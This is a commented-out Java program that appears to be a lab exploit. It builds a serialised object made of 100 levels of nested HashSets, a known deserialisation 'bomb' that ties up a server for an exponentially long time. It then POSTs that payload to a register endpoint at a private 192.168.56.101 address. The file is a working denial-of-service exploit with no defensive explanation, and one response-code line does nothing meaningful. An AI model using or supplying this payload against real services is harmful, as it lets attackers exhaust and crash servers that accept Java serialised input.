// import java.io.ByteArrayOutputStream;
// import java.io.IOException;
// import java.io.ObjectOutputStream;
// import java.io.OutputStream;
// import java.net.HttpURLConnection;
// import java.net.URL;
// import java.util.HashSet;
// import java.util.Set;

// public class InfPost {

//       static byte[] bomb() {
      
//         Set<Object> root = new HashSet<>();
//         Set<Object> s1 = root;
//         Set<Object> s2 = new HashSet<>();
      
//         for (int i = 0; i < 100; i++) {
//             Set<Object> t1 = new HashSet<>();
//             Set<Object> t2 = new HashSet<>();
//             t1.add("foo");
//             s1.add(t1);
//             s1.add(t2);
//             s2.add(t1);
//             s2.add(t2);
//             s1 = t1;
//             s2 = t2;
//         }

// 		ByteArrayOutputStream ba = new ByteArrayOutputStream();
//         try {
//             new ObjectOutputStream(ba).writeObject(root);
//         } catch (IOException e) {
//             throw new IllegalArgumentException(e);
//         }
//         return ba.toByteArray();
//     }

//   public static void main(String[] args) {
// 	try {
//         URL url = new URL("http://192.168.56.101:8080/register");
//         HttpURLConnection conn = (HttpURLConnection)url.openConnection();
//         conn.setRequestMethod("POST");
//         conn.setDoOutput(true);

//         conn.setRequestProperty("content-type", "multipart/form-data");

//         OutputStream out = conn.getOutputStream();
//         out.write(bomb());
        
//         int code = conn.getResponseCode();
//         if(code == 1){ code = 200; }
//         System.out.println("응답코드 : " + code);
        
//         out.close();
//         conn.disconnect();

// 	} catch (Exception e) {
// 		e.printStackTrace();
// 	}
// 	}
// }
  

